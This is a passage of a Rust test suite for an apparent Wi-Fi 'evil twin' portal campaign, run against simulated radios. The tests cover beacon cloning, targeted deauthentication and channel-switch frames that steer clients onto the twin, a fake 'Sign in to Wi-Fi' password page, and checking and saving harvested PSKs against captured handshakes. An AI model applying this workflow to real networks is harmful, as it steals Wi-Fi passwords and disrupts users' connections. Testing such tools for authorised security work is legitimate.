        let stop = Arc::new(AtomicBool::new(false));
        let done = Arc::new(AtomicBool::new(false));
        let stop_thread = Arc::clone(&stop);
        let done_thread = Arc::clone(&done);
        let handle = std::thread::spawn(move || {
            let mut campaign = campaign;
            let mut cx = CampaignContext::new(stop_thread, Box::new(|_message| {}));
            let _ = campaign.loop_body(&mut cx);
            done_thread.store(true, Ordering::SeqCst);
            let _ = campaign.teardown();
            campaign
        });
        (stop, done, handle)
    }

    fn parked(mac_str: &str, bssid: &str) -> (String, Client) {
        let mut client = Client::new(MacAddress::parse(mac_str).expect("mac"));
        client.bssid = Some(Bssid::parse(bssid).expect("bssid"));
        (mac_str.to_string(), client)
    }

    // ----- verify_psk ----------------------------------------------------------------

    #[test]
    fn verify_psk_true_for_matching_false_for_wrong_none_without_handshake() {
        let hs = crackable_hs(PSK);
        assert_eq!(verify_psk(PSK, Some(&hs), SSID.as_bytes()), Some(true));
        assert_eq!(verify_psk("WrongPassword", Some(&hs), SSID.as_bytes()), Some(false));
        assert_eq!(verify_psk(PSK, None, SSID.as_bytes()), None);
        // No crackable pair (a truncated / no-message capture) judges nothing.
        let empty = EapolHandshake::new(Bssid::new(BSSID), MacAddress::new(CLIENT));
        assert_eq!(verify_psk(PSK, Some(&empty), SSID.as_bytes()), None);
    }

    // ----- save_portal_psk ---------------------------------------------------------------

    #[test]
    fn save_portal_psk_writes_exact_verdict_lines_and_a_new_file_each_time() {
        let dir = temp_dir("save");
        let path = save_portal_psk(&dir, Some(SSID), BSSID_STR, CLIENT_STR, PSK, Some(true))
            .expect("save");
        assert!(path.to_string_lossy().ends_with("_portal_psk.txt"));
        let text = fs::read_to_string(&path).expect("read");
        assert!(text.contains(&format!("SSID:  {SSID}")), "{text}");
        assert!(text.contains(&format!("BSSID: {BSSID_STR}")), "{text}");
        assert!(text.contains(&format!("Client: {CLIENT_STR}")), "{text}");
        assert!(text.contains(&format!("PSK:   {PSK}")), "{text}");
        assert!(text.contains("State: verified against captured handshake"), "{text}");
        assert!(!text.contains("does NOT match"), "{text}");

        let wrong = save_portal_psk(&dir, Some(SSID), BSSID_STR, CLIENT_STR, PSK, Some(false))
            .expect("save");
        assert_ne!(wrong, path);
        assert!(
            fs::read_to_string(&wrong).expect("read").contains("does NOT match captured handshake")
        );
        let unverified =
            save_portal_psk(&dir, Some(SSID), BSSID_STR, CLIENT_STR, PSK, None).expect("save");
        assert!(
            fs::read_to_string(&unverified)
                .expect("read")
                .contains("unverified (no crackable handshake captured)")
        );
        // A hidden target saves as <hidden>.
        let hidden = save_portal_psk(&dir, None, BSSID_STR, CLIENT_STR, PSK, None).expect("save");
        assert!(fs::read_to_string(&hidden).expect("read").contains("SSID:  <hidden>"));
    }

    // ----- visibility / eligibility ---------------------------------------------------------

    #[test]
    fn visible_and_ineligible_reasons_in_order() {
        assert!(PortalCampaign::visible(&full_target()));
        assert!(PortalCampaign::visible(&target(Some(beacon()), Some(SSID), vec![AKM_SAE], true)));
        assert!(!PortalCampaign::visible(&target(Some(beacon()), Some(SSID), vec![], true)));
        assert!(!PortalCampaign::visible(&target(Some(beacon()), None, vec![AKM_PSK], true)));
        assert_eq!(PortalCampaign::ineligible_reason(&full_target()), None);
        assert_eq!(
            PortalCampaign::ineligible_reason(&target(Some(beacon()), Some(SSID), vec![], true)),
            Some("Needs a PSK or SAE network".to_string())
        );
        assert_eq!(
            PortalCampaign::ineligible_reason(&target(
                Some(beacon()),
                Some(SSID),
                vec![AKM_PSK],
                false
            )),
            Some("Needs a WPA2/WPA3 network".to_string())
        );
        assert_eq!(
            PortalCampaign::ineligible_reason(&target(None, Some(SSID), vec![AKM_PSK], true)),
            Some("no beacon captured yet".to_string())
        );
    }

    // ----- construction ------------------------------------------------------------------------

    #[test]
    fn constructor_refuses_beaconless_and_hidden_targets() {
        let dir = temp_dir("ctor");
        let array = FakeArray::new(full_target(), Vec::new());
        let err = PortalCampaign::new(
            Arc::new(array.clone()),
            target(None, Some(SSID), vec![AKM_PSK], true),
            input(SimIface::new(1), 11, BSSID_STR, &dir),
            dir.join("captures"),
        )
        .err()
        .expect("beaconless refused");
        assert!(err.contains("beacon"), "{err}");
        let err = PortalCampaign::new(
            Arc::new(array),
            target(Some(beacon()), None, vec![AKM_PSK], true),
            input(SimIface::new(1), 11, BSSID_STR, &dir),
            dir.join("captures"),
        )
        .err()
        .expect("hidden refused");
        assert!(err.contains("hidden"), "{err}");
    }

    #[test]
    fn twin_beacon_and_bssid_mode() {
        let dir = temp_dir("twin");
        let array = FakeArray::new(full_target(), Vec::new());
        let same = campaign(
            full_target(),
            array.clone(),
            input(SimIface::new(1), 11, BSSID_STR, &dir),
            &dir,
        );
        assert!(same.same_bssid);
        assert_eq!(&same.twin_beacon[10..16], &BSSID);
        assert_eq!(&same.twin_beacon[16..22], &BSSID);
        let diff = campaign(
            full_target(),
            array,
            input(SimIface::new(1), 11, "94:83:c4:8c:3f:79", &dir),
            &dir,
        );
        assert!(!diff.same_bssid);
        assert_eq!(&diff.twin_beacon[10..16], &BSSID_OTHER);
        assert_eq!(&diff.twin_beacon[16..22], &BSSID_OTHER);
        // The clone is an open rewrite of the target's beacon onto the host channel.
        assert_eq!(
            diff.twin_beacon,
            open_beacon_clone(&beacon(), 11, Some(&BSSID_OTHER)).expect("clone")
        );
    }

    #[test]
    fn defaults_exposed_and_used_by_input() {
        assert_eq!(
            (DEFAULT_PORTAL_TITLE, DEFAULT_PORTAL_MESSAGE, DEFAULT_PORTAL_BUTTON_TEXT),
            ("Sign in to Wi-Fi", "Enter the Wi-Fi password to continue.", "Connect")
        );
        let inp = PortalInput::new(Box::new(SimIface::new(1)), Channel::new(11), BSSID_STR);
        assert_eq!(inp.title, DEFAULT_PORTAL_TITLE);
        assert_eq!(inp.message, DEFAULT_PORTAL_MESSAGE);
        assert_eq!(inp.button_text, DEFAULT_PORTAL_BUTTON_TEXT);
        assert_eq!(inp.redirect_url, "");
        assert_eq!(inp.portal_dir, "");
        assert!(inp.members.is_empty());
    }

    // ----- check_psk ------------------------------------------------------------------------------

    #[test]
    fn check_psk_rejects_malformed_saves_valid_and_needs_no_handshake() {
        let dir = temp_dir("check");
        let mut ap = full_target();
        ap.handshakes.insert(MacAddress::new(CLIENT), crackable_hs(PSK));
        let array = FakeArray::new(ap.clone(), Vec::new());
        let camp = campaign(ap.clone(), array, input(SimIface::new(1), 11, BSSID_STR, &dir), &dir);

        // Malformed / control-char PSK: rejected, nothing saved.
        assert_eq!(camp.check_psk(CLIENT_STR, "short"), None);
        assert_eq!(camp.check_psk(CLIENT_STR, "bad\0password"), None);
        let harvest = camp.harvest_snapshot();
        assert!(!harvest.captured);
        assert!(harvest.saved_paths.is_empty());
        assert!(harvest.captured_psks.is_empty());

        // Valid + matching handshake: verified, saved, booked.
        assert_eq!(camp.check_psk(CLIENT_STR, PSK), Some(true));
        let harvest = camp.harvest_snapshot();
        assert!(harvest.captured);
        assert_eq!(harvest.saved_paths.len(), 1);
        assert!(
            fs::read_to_string(&harvest.saved_paths[0])
                .expect("read")
                .contains("verified against captured handshake")
        );
        assert_eq!(
            harvest.captured_psks,
            vec![(CLIENT_STR.to_string(), PSK.to_string(), Some(true))]
        );

        // Valid + wrong PSK: False, saved, booked.
        assert_eq!(camp.check_psk(CLIENT_STR, "WrongPassword"), Some(false));
        let harvest = camp.harvest_snapshot();
        assert_eq!(harvest.saved_paths.len(), 2);
        assert_eq!(
            harvest.captured_psks.last().cloned(),
            Some((CLIENT_STR.to_string(), "WrongPassword".to_string(), Some(false)))
        );

        // A client with no captured handshake still saves, as unverified (None).
        let dir2 = temp_dir("check2");
        let camp2 = campaign(
            full_target(),
            FakeArray::new(full_target(), Vec::new()),
            input(SimIface::new(1), 11, BSSID_STR, &dir2),
            &dir2,
        );
        assert_eq!(camp2.check_psk(CLIENT_STR, "hunter22"), None);
        let harvest = camp2.harvest_snapshot();
        assert_eq!(harvest.saved_paths.len(), 1);
        assert!(harvest.captured);
        assert!(
            fs::read_to_string(&harvest.saved_paths[0])
                .expect("read")
                .contains("unverified (no crackable handshake captured)")
        );
    }

    // ----- auto-stop ---------------------------------------------------------------------------------

    #[test]
    fn check_auto_stop_only_after_a_verified_password() {
        let dir = temp_dir("autostop");
        let mut ap = full_target();
        ap.handshakes.insert(MacAddress::new(CLIENT), crackable_hs(PSK));
        let camp = campaign(
            ap.clone(),
            FakeArray::new(ap, Vec::new()),
            input(SimIface::new(1), 11, BSSID_STR, &dir),
            &dir,
        );
        assert!(!camp.psk_verified());
        assert_eq!(camp.check_psk(CLIENT_STR, "WrongPassword"), Some(false)); // saved, but unverified
        assert!(!camp.psk_verified());
        assert_eq!(camp.check_psk(CLIENT_STR, PSK), Some(true));
        assert!(camp.psk_verified());

        // No crackable handshake: the verdict is None and the portal keeps running.
        let camp2 = campaign(
            full_target(),
            FakeArray::new(full_target(), Vec::new()),
            input(SimIface::new(1), 11, BSSID_STR, &dir),
            &dir,
        );
        assert_eq!(camp2.check_psk(CLIENT_STR, "hunter22"), None);
        assert!(!camp2.psk_verified());
    }

    // ----- steering (direct pass; the loop tests cover the cadence) --------------------------------

    #[test]
    fn steer_pass_kicks_parked_clients_with_targeted_deauth() {
        let dir = temp_dir("steer");
        let iface = SimIface::new(11); // the host already sits on the target channel
        let array = FakeArray::new(full_target(), vec![parked(CLIENT_STR, BSSID_STR)]);
        let mut camp =
            campaign(full_target(), array, input(iface.clone(), 11, BSSID_STR, &dir), &dir);
        camp.steer_pass();
        assert_eq!(camp.steering.deauth_sent, 3);
        assert_eq!(camp.steering.passes, 1);
        let deauths: Vec<Vec<u8>> = iface.sent().into_iter().filter(|f| f[0] == 0xC0).collect();
        assert!(!deauths.is_empty());
        // Unicast, one client at a time.
        assert!(deauths.iter().all(|f| f[4..10] == CLIENT));
    }

    #[test]
    fn steer_pass_invites_and_kicks_on_the_second_card_when_the_twin_sits_elsewhere() {
        let dir = temp_dir("steer2");
        let host = SimIface::new(6);
        let member = SimIface::new(11);
        let array = FakeArray::new(full_target(), vec![parked(CLIENT_STR, BSSID_STR)]);
        let mut inp = input(host.clone(), 6, BSSID_STR, &dir);
        inp.members.push(SteerCard {
            iface: Box::new(member.clone()),
            supported_channels: vec![Channel::new(1), Channel::new(6), Channel::new(11)],
        });
        let mut camp = campaign(full_target(), array, inp, &dir);
        camp.steer_pass();
        assert!(camp.steering.csa_sent > 0);
        assert!(camp.steering.deauth_sent > 0);
        assert_eq!(camp.steering.btm_sent, 0); // same BSSID: no neighbor to steer toward
        let member_sent = member.sent();
        assert!(member_sent.iter().any(|f| f[0] == 0x80)); // the CSA bursts ride the second card
        assert!(member_sent.iter().any(|f| f[0] == 0xC0)); // targeted deauth too
        assert!(!host.sent().iter().any(|f| f[0] == 0xC0)); // the host card stays clean
    }

    #[test]
    fn steer_pass_idle_when_no_card_reaches_the_target_channel() {
        let dir = temp_dir("steer3");
        let host = SimIface::new(6);
        let array = FakeArray::new(full_target(), vec![parked(CLIENT_STR, BSSID_STR)]);
        let mut camp =
            campaign(full_target(), array, input(host.clone(), 6, BSSID_STR, &dir), &dir);
        camp.steer_pass();
        assert_eq!(camp.steering.passes, 0);
        assert_eq!(camp.steering.csa_sent, 0);
        assert!(host.sent().is_empty());
    }

    // ----- target_clients ------------------------------------------------------------------------------

    #[test]
    fn target_clients_excludes_stations_holding_a_twin_lease() {
        let dir = temp_dir("leased");
        let array = FakeArray::new(
            full_target(),
            vec![parked(CLIENT_STR, BSSID_STR), parked(CLIENT2_STR, BSSID_STR)],
        );
        let mut camp =
            campaign(full_target(), array, input(SimIface::new(11), 11, BSSID_STR, &dir), &dir);
        // A responder whose netstack leased an address to CLIENT: that station
        // is on the twin; one that merely associated (no lease) is steerable.
        let twin = open_beacon_clone(&beacon(), 11, None).expect("twin");
        let mut responder = PortalAp::new(
            BSSID,
            SSID.as_bytes().to_vec(),
            Channel::new(11),
            twin,
            PortalApOptions::new(),
        );
        let mut data_iface = SimIface::new(11);
        let auth = auth_req(&BSSID, &CLIENT);
        responder.handle_packet(&mut data_iface, &parse(&auth));
        let assoc = assoc_req(&BSSID, &CLIENT, SSID.as_bytes(), &[], 11, None, None);
        responder.handle_packet(&mut data_iface, &parse(&assoc));
        let discover = data_frame(&CLIENT, 0x0800, &dhcp_ip(1, None));
        responder.handle_packet(&mut data_iface, &parse(&discover));
        let request = data_frame(&CLIENT, 0x0800, &dhcp_ip(3, Some([10, 42, 42, 2])));
        responder.handle_packet(&mut data_iface, &parse(&request));
        camp.responder = Some(responder);
        assert_eq!(camp.target_clients(), vec![CLIENT2]);
    }

    // ----- the loop -------------------------------------------------------------------------------------

    #[test]
    fn loop_same_bssid_seeds_templates_ignores_strays_and_restores_channel() {
        let dir = temp_dir("loop-same");
        let portal_dir = dir.join("portal");
        let iface = SimIface::new(1);
        let array = FakeArray::new(full_target(), Vec::new());
        let camp = campaign(
            full_target(),
            array.clone(),
            input(iface.clone(), 6, BSSID_STR, &portal_dir),
            &dir,
        );
        let (stop, _done, handle) = spawn_loop(camp);
        assert!(
            wait_for(
                || portal_dir.join("index.html").exists()
                    && portal_dir.join("result.html").exists(),
                Duration::from_secs(2)
            ),
            "templates seeded"
        );
        assert_eq!(array.stray_beacons(), vec![(BSSID_STR.to_string(), Channel::new(6))]);
        assert!(array.evil_twins().is_empty());
        assert!(array.injected_beacons().is_empty());
        assert_eq!(iface.current_channel(), 6);
        assert!(!iface.sent().is_empty(), "the twin beacon is on the air");
        stop.store(true, Ordering::SeqCst);
        let camp = handle.join().expect("loop thread");
        assert_eq!(iface.fake_mac_clears(), 1);
        assert!(array.stray_beacons().is_empty());
        assert_eq!(array.unignored(), vec![BSSID_STR.to_string()]);
        assert_eq!(iface.current_channel(), 11); // radio returned to the target channel
        assert!(!camp.responder.as_ref().expect("responder").stray_deauth()); // same-BSSID: no kicks
    }

    #[test]
    fn teardown_survives_a_dead_card_and_still_unignores_stray_beacons() {
        let dir = temp_dir("loop-dead");
        let iface = SimIface::new(1);
        let array = FakeArray::new(full_target(), Vec::new());
        let camp = campaign(
            full_target(),
            array.clone(),
            input(iface.clone(), 6, BSSID_STR, &dir.join("p")),
            &dir,
        );
        let (stop, _done, handle) = spawn_loop(camp);
        assert!(wait_for(|| !iface.sent().is_empty(), Duration::from_secs(2)), "beacon on the air");
        iface.clear_fails.store(true, Ordering::SeqCst);
        iface.set_channel_fails.store(true, Ordering::SeqCst);
        stop.store(true, Ordering::SeqCst);
        let _camp = handle.join().expect("teardown must not raise through a dead card");
        assert_eq!(array.unignored(), vec![BSSID_STR.to_string()]); // un-ignored anyway
    }

    #[test]
    fn loop_marks_a_differently_bssid_twin_evil_and_records_beacon() {
        let dir = temp_dir("loop-diff");
        let iface = SimIface::new(1);
        let array = FakeArray::new(full_target(), Vec::new());
        let other = "94:83:c4:8c:3f:79";
        let camp = campaign(
            full_target(),
            array.clone(),
            input(iface.clone(), 1, other, &dir.join("p")),
            &dir,
        );
        let (stop, _done, handle) = spawn_loop(camp);
        assert!(wait_for(|| !iface.sent().is_empty(), Duration::from_secs(2)), "beacon on the air");
        assert_eq!(array.evil_twins(), vec![other.to_string()]);
        assert_eq!(
            array.injected_beacons(),
            vec![open_beacon_clone(&beacon(), 1, Some(&BSSID_OTHER)).expect("clone")]
        );
        assert!(array.stray_beacons().is_empty()); // a foreign BSSID is not ignored
        stop.store(true, Ordering::SeqCst);
        let camp = handle.join().expect("loop thread");
        assert!(camp.responder.as_ref().expect("responder").stray_deauth()); // foreign BSSID: kicks stay on
        assert!(array.unignored().is_empty()); // never ignored, nothing to un-ignore
    }

    #[test]
    fn loop_releases_the_radio_once_a_password_verifies() {
        let dir = temp_dir("loop-verified");
        let mut ap = full_target();
        ap.handshakes.insert(MacAddress::new(CLIENT), crackable_hs(PSK));
        let array = FakeArray::new(ap.clone(), Vec::new());
        let iface = SimIface::new(1);
        let camp = campaign(ap, array, input(iface.clone(), 11, BSSID_STR, &dir.join("p")), &dir);
        let hook = Arc::clone(&camp.psk_handler);
        let (stop, done, handle) = spawn_loop(camp);
        assert!(wait_for(|| !iface.sent().is_empty(), Duration::from_secs(2)), "beacon on the air");
        assert_eq!(hook(CLIENT, PSK), Some(true));
        // The loop breaks on its own: no stop signal was sent.
        assert!(
            wait_for(|| done.load(Ordering::SeqCst), Duration::from_secs(2)),
            "loop released on verification"
        );
        let camp = handle.join().expect("loop thread");
        assert!(camp.psk_verified());
        assert_eq!(iface.current_channel(), 11); // teardown restored the target channel
        let _ = stop;
    }

    #[test]
    fn loop_steers_parked_clients_with_targeted_deauth() {
        let dir = temp_dir("loop-steer");
        let iface = SimIface::new(11); // the host already sits on the target channel
        let array = FakeArray::new(full_target(), vec![parked(CLIENT_STR, BSSID_STR)]);
        let camp = campaign(
            full_target(),
            array,
            input(iface.clone(), 11, BSSID_STR, &dir.join("p")),
            &dir,
        );
        let (stop, _done, handle) = spawn_loop(camp);
        let landed = wait_for(|| iface.sent().iter().any(|f| f[0] == 0xC0), Duration::from_secs(3));
        stop.store(true, Ordering::SeqCst);
        let _camp = handle.join().expect("loop thread");
        assert!(landed, "a steering deauth landed");
        let deauths: Vec<Vec<u8>> = iface.sent().into_iter().filter(|f| f[0] == 0xC0).collect();
        assert!(deauths.iter().all(|f| f[4..10] == CLIENT)); // unicast, one client at a time
    }

    // ----- data-path helpers (the lease-exclusion fixture) ------------------------------------------

    fn parse(frame: &[u8]) -> wifit3_protocol::packet::Packet {
        WlanFrameParser::parse_80211_frame(frame, 0).expect("parse")
    }

    fn data_frame(client: &[u8; 6], ethertype: u16, payload: &[u8]) -> Vec<u8> {
        let mut frame = data_header(true, &BSSID, client);
        frame.extend_from_slice(crate::portal::netstack::LLC_SNAP);
        frame.extend_from_slice(&ethertype.to_be_bytes());
        frame.extend_from_slice(payload);
        frame
    }

    fn dhcp_msg(msg_type: u8, requested_ip: Option<[u8; 4]>) -> Vec<u8> {
        let mut pkt = vec![0u8; 240];
        pkt[0] = 1;
        pkt[1] = 1;
        pkt[2] = 6;
        pkt[4..8].copy_from_slice(&0x11223344u32.to_be_bytes());
        pkt[28..34].copy_from_slice(&CLIENT);
        pkt[236..240].copy_from_slice(b"\x63\x82\x53\x63");
        let mut opts = vec![53, 1, msg_type];
        if let Some(ip) = requested_ip {
            opts.extend_from_slice(&[50, 4]);
            opts.extend_from_slice(&ip);
        }
        opts.push(255);
        pkt.extend_from_slice(&opts);
        pkt
    }

    fn dhcp_ip(msg_type: u8, requested_ip: Option<[u8; 4]>) -> Vec<u8> {
        let udp = build_udp(
            &[0, 0, 0, 0],
            68,
            &[255, 255, 255, 255],
            67,
            &dhcp_msg(msg_type, requested_ip),
        );
        build_ipv4(&[0, 0, 0, 0], &[255, 255, 255, 255], 17, &udp, 7)
    }
}
